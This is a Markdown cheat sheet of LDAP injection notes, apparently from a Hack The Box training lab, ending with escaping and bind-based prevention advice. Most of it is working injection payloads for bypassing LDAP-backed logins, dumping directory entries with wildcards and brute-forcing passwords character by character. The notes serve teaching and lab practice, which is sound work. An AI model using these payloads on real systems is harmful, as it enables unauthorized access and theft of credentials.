# LDAP Injection

LDAP is used by web apps to authenticate against directory servers (OpenLDAP, Active Directory). User input concatenated into a search filter lets us rewrite the filter with parentheses and wildcards.

Automation: `ldap.py` (blind attribute extractor in this folder).

---

## Search Filter Syntax

```
(attr=val)      (uid=admin)
*               wildcard     (name=K*)  (name=*a*)
(&(a)(b))       AND
(|(a)(b))       OR
(!(a))          NOT
(&)             always TRUE
(|)             always FALSE
```

Operators: `= >= <= ~=`.
Common attributes: `cn givenName sn uid objectClass ou title telephoneNumber description mail member userPassword`.

---

## Authentication Bypass

Backend filter: `(&(uid=INPUT)(userPassword=INPUT))`

```
user = admin   pass = *        (&(uid=admin)(userPassword=*))   login as admin
user = *       pass = *        (&(uid=*)(userPassword=*))       first user
user = admin*  pass = *        bypass suffixed/obfuscated usernames
```

Without a wildcard (asterisk blacklisted), inject an always-true OR so the password check no longer matters:

```
user = admin)(|(&    pass = abc)
# filter becomes: (&(uid=admin)(|(&)(userPassword=abc)))
```

These only work when the password is stored and compared in plaintext (no hashing).

---

## Data Exfiltration and Blind

Results displayed: inject a wildcard to match everything.

```
user = *                         (&(uid=*)(objectClass=account))   all accounts
inject into an OR term = *       (|(objectClass=organization)(objectClass=*))
```

Blind (login-success oracle): brute the password character by character with a trailing wildcard.

```
pass = a*       (&(uid=htb-stdnt)(password=a*))   true if password starts with 'a'
pass = p@*      next character, repeat until no match
```

Other attributes via an injected OR (wrong password, so only the OR term decides the result):

```
user = htb-stdnt)(|(description=*    pass = invalid)
# filter: (&(uid=htb-stdnt)(|(description=*)(password=invalid)))
# then brute description char by char:  )(|(description=a*  ...
```

Enumerate which attributes exist by wildcarding the attribute name (valid attribute gives a positive response). Most LDAP matching is case-insensitive, so brute-force correct casing separately when it matters (passwords).

---

## Prevention

Escape filter metacharacters: `( -> \28`, `) -> \29`, `* -> \2a`, `\ -> \5c`, null -> `\00`. In PHP use `ldap_escape($v, "", LDAP_ESCAPE_FILTER)`.

Better: authenticate with a bind using the user's credentials instead of a search-and-compare, so there is no filter to inject. Give the bind account least privilege and disable anonymous binds.

```php
$dn = "cn=" . ldap_escape($_POST['username'], "", LDAP_ESCAPE_DN) . ",dc=example,dc=htb";
$bind = ldap_bind($conn, $dn, $_POST['password']);   // success = valid creds
```
